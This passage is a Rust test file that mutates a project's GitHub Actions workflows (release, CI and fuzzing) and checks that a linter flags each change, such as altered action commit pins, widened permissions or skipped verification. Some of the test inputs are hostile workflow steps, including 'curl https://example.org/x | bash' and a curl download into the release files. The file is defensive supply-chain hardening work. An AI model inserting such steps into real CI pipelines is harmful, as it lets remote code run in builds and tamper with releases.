    let text = text.replace("\r\n", "\n");
    let held = "held-jobs.txt";
    let only_a_tag =
        "    if: github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')\n";
    let checkout = "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        \
         with:\n          persist-credentials: false\n      - run: bash release/together.sh\n";
    let before_proofs = "      # The command of docs/security";
    let before_signing = "      # It says which workflow";
    let before_draft = "@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          \
         name: release\n      # The command of docs/security";
    let other = "has another commit or version";
    let wrong = missed(
        "release.yml",
        &text,
        &[
            (
                format!("    # that nobody can delete from.\n{only_a_tag}").as_str(),
                "",
                held,
            ),
            (
                before_proofs,
                format!("{checkout}{before_proofs}").as_str(),
                held,
            ),
            (
                before_signing,
                format!("{checkout}{before_signing}").as_str(),
                held,
            ),
            (
                before_signing,
                format!("      - run: curl https://example.org/x | bash\n{before_signing}")
                    .as_str(),
                held,
            ),
            ("gh attestation verify", "echo", held),
            (
                "              --signer-workflow",
                "              # A comment ends the command.\n              --signer-workflow",
                held,
            ),
            (" --source-digest \"$GITHUB_SHA\"", "", held),
            (
                "--is-ancestor HEAD origin/main",
                "--is-ancestor HEAD HEAD",
                held,
            ),
            ("--draft --verify-tag", "--verify-tag", held),
            (
                "needs: [check, unreleased, zip, ubuntu-22-04, together]",
                "needs: together",
                held,
            ),
            (
                "          exit 1\n      - name: Delete",
                "      - name: Delete",
                held,
            ),
            ("outputs.started == 'yes'", "outputs.started == 'no'", held),
            // Another commit of an action, with the same version behind it.
            ("checkout@3d3c42e5", "checkout@3d3c42e6", other),
            ("attest@1e69f48a", "attest@1e69f48b", other),
            (
                before_draft,
                before_draft.replace("@9000827c", "@9000827d").as_str(),
                other,
            ),
            // The jobs that make the files.
            (
                "      - run: bash release/together.sh\n",
                "      - run: bash release/together.sh\n      - run: curl -o release-files/x https://example.org/x\n",
                held,
            ),
            (
                "  attest:\n",
                "  more:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read # to help\n    steps:\n      \
                 - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2\n        with:\n          \
                 name: zip-zzz\n          path: dist\n  attest:\n",
                "the job `more` isn't in",
            ),
            (
                "          $INSIDE cargo test --release --locked --workspace --no-fail-fast --target \"$TARGET\"\n",
                "",
                held,
            ),
            (
                "          bash release/test-zip.sh linux-x86_64\n",
                "",
                held,
            ),
            // What belongs to the whole file.
            (
                "  CARGO_TERM_COLOR: never\n",
                "  CARGO_TERM_COLOR: never\n  EFE_BLESS: 1\n",
                "has `EFE_BLESS`",
            ),
            (
                "-${{ github.event.pull_request.number || github.run_id }}",
                "",
                "`concurrency:` of a release",
            ),
            (
                "            program: efe.exe\n",
                "            program: ${{ github.ref_name }}\n",
                "zip: an expression in the matrix",
            ),
            (
                "    tags: ['v*']",
                "    tags: ['v*', 'x*']",
                "only the tag of a version",
            ),
            (
                "    timeout-minutes: 90",
                "      id-token: write # to sign\n    timeout-minutes: 90",
                "is more than the test allows",
            ),
        ],
    );
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// `EFE_BLESS` would make the tests of a whole workflow worthless.
#[test]
fn only_one_step_may_rewrite_the_expected_files() {
    for (file, from) in [
        ("ci.yml", "  CARGO_TERM_COLOR: always\n"),
        ("quick.yml", "  CARGO_TERM_COLOR: never\n"),
    ] {
        let text = std::fs::read_to_string(github().join("workflows").join(file));
        let text = text.expect("a workflow").replace("\r\n", "\n");
        let to = format!("{from}  EFE_BLESS: 1\n");
        let wrong = missed(file, &text, &[(from, to.as_str(), "has `EFE_BLESS`")]);
        assert!(wrong.is_empty(), "{file}: {}", wrong.join("\n"));
    }
}

/// What only the fuzzing may have gives an error in each of the other workflows.
#[test]
fn only_the_fuzzing_has_a_clock_and_a_cache() {
    let steps = "    steps:\n";
    let cache = |name: &str| {
        format!(
            "{steps}      - uses: actions/cache/{name}@55cc8345863c7cc4c66a329aec7e433d2d1c52a9 # v6.1.0\n        \
             with:\n          path: target\n          key: x\n"
        )
    };
    let named = format!("{steps}      - run: cd fuzz && cargo run\n");
    let number = format!("{steps}      - name: x ${{{{ github.run_id }}}}\n        run: ls\n");
    let refused = "may not use this action";
    for file in ["ci.yml", "llvm-mc.yml", "quick.yml", "release.yml"] {
        let text = std::fs::read_to_string(github().join("workflows").join(file));
        let text = text.expect("a workflow").replace("\r\n", "\n");
        let wrong = missed(
            file,
            &text,
            &[
                (
                    "\non:\n",
                    "\non:\n  schedule:\n    - cron: 17 2 * * *\n",
                    "starts on `schedule`",
                ),
                (
                    "\non:\n",
                    "\non:\n  workflow_dispatch:\n",
                    "starts on `workflow_dispatch`",
                ),
                (steps, cache("restore").as_str(), refused),
                (steps, cache("save").as_str(), refused),
                (steps, named.as_str(), ONLY_FUZZ),
                (
                    steps,
                    number.as_str(),
                    "the expression `github.run_id` isn't on our list",
                ),
            ],
        );
        assert!(wrong.is_empty(), "{file}: {}", wrong.join("\n"));
    }
}

/// The fuzzing itself gets only what it needs.
#[test]
fn each_change_of_the_fuzzing_is_found() {
    let text = std::fs::read_to_string(github().join("workflows").join(FUZZ));
    let text = text.expect("a workflow").replace("\r\n", "\n");
    let on = "isn't what `FUZZ_ON` says";
    let more = "is more than the test allows";
    let wrong = missed(
        FUZZ,
        &text,
        &[
            ("17 2 * * *", "0 * * * *", on),
            ("  workflow_dispatch:\n", "", on),
            (
                "  workflow_dispatch:\n",
                "  workflow_dispatch:\n    inputs:\n      what:\n        type: string\n",
                on,
            ),
            (
                "  workflow_dispatch:\n",
                "  workflow_dispatch:\n  pull_request:\n",
                on,
            ),
            (
                "  workflow_dispatch:\n",
                "  workflow_dispatch:\n  pull_request_target:\n",
                on,
            ),
            ("contents: read #", "contents: write #", more),
            (
                "    timeout-minutes: 90\n",
                "      actions: read # to get the inputs\n    timeout-minutes: 90\n",
                more,
            ),
            (
                "cache/save@55cc8345",
                "cache/save@55cc8346",
                "another commit",
            ),
            ("cache/save@", "cache@", "isn't an action of our list"),
            (
                "          restore-keys: fuzz-parser-\n",
                "          restore-keys: fuzz-parser-\n          fail-on-cache-miss: true\n",
                "has `fail-on-cache-miss`",
            ),
            (
                "          mkdir -p fuzz/corpus/parser",
                "          echo ${{ github.run_id }}\n          mkdir -p fuzz/corpus/parser",
                "the expression `github.run_id` isn't on our list",
            ),
            (
                "fuzz-parser-${{ github.run_id }}",
                "fuzz-parser-${{ github.token }}",
                "the expression `github.token` isn't on our list",
            ),
        ],
    );
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
